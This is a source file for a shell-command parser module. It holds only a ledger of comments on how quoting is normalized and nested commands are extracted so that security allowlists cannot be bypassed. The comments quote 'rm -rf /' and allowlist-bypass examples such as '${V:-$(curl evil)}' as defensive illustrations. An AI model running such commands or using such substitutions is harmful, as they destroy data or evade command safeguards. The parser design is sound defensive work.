// SPDX-License-Identifier: GPL-3.0-or-later
module shellcommandparser

// Complete pinned-source comment ledger. The V logic carries adapted inline
// comments; these originals retain exact source provenance and intent.

// RUST_COMMENT_001_L563
// // Build a normalized command string from individual words, stripping shell

// RUST_COMMENT_002_L564
// // quotes so that security patterns match regardless of quoting style.

// RUST_COMMENT_003_L565
// // For example, both `rm -rf '/'` and `rm -rf /` normalize to "rm -rf /".

// RUST_COMMENT_004_L566
// //

// RUST_COMMENT_005_L567
// // If any word fails to normalize, we return None so that `extract_commands`

// RUST_COMMENT_006_L568
// // returns None — the same as a shell parse failure. The caller then falls

// RUST_COMMENT_007_L569
// // back to raw-input matching with always_allow disabled.

// RUST_COMMENT_008_L637
// // Extract nested commands from command substitutions, process substitutions, etc.

// RUST_COMMENT_009_L650
// /// Normalizes a shell word by stripping quoting syntax and returning the

// RUST_COMMENT_010_L651
// /// semantic (unquoted) value. Returns `None` if word parsing fails.

// RUST_COMMENT_011_L698
// // For parameter expansions, command substitutions, and arithmetic expressions,

// RUST_COMMENT_012_L699
// // preserve the original source text so that patterns like `\$HOME` continue

// RUST_COMMENT_013_L700
// // to match.

// RUST_COMMENT_014_L729
// // The parser pairs DuplicateInput/DuplicateOutput with

// RUST_COMMENT_015_L730
// // IoFileRedirectTarget::Duplicate (not Filename), so the

// RUST_COMMENT_016_L731
// // target match above will return Skip before we reach here.

// RUST_COMMENT_017_L732
// // These arms are kept for defensiveness.

// RUST_COMMENT_018_L879
// // The arithmetic body may contain `$(...)` or `${...}` that bash will

// RUST_COMMENT_019_L880
// // evaluate before doing arithmetic. Re-parse to extract those.

// RUST_COMMENT_020_L881
// // We propagate parse failures with `?` so that callers fail closed

// RUST_COMMENT_021_L882
// // (treating the whole input as a parse failure) rather than silently

// RUST_COMMENT_022_L883
// // dropping commands hidden inside content brush couldn't tokenize.

// RUST_COMMENT_023_L898
// /// Re-parses a string as a bash word and recurses into its pieces to extract

// RUST_COMMENT_024_L899
// /// any nested command substitutions. Returns `None` (failing closed) if brush

// RUST_COMMENT_025_L900
// /// cannot tokenize the input, so callers treat allowlist decisions about this

// RUST_COMMENT_026_L901
// /// input as untrusted.

// RUST_COMMENT_027_L911
// /// Recurses into the string-typed fields of a parameter expansion that bash

// RUST_COMMENT_028_L912
// /// will subject to command substitution at expansion time, mirroring the

// RUST_COMMENT_029_L913
// /// arithmetic expansion handling. Failing to extend this when adding new

// RUST_COMMENT_030_L914
// /// `ParameterExpr` variants risks an allowlist bypass via e.g.

// RUST_COMMENT_031_L915
// /// `${V:-$(curl evil)}`, `${V/pat/$(curl evil)}`, `${V:$(($(curl))):1}`.

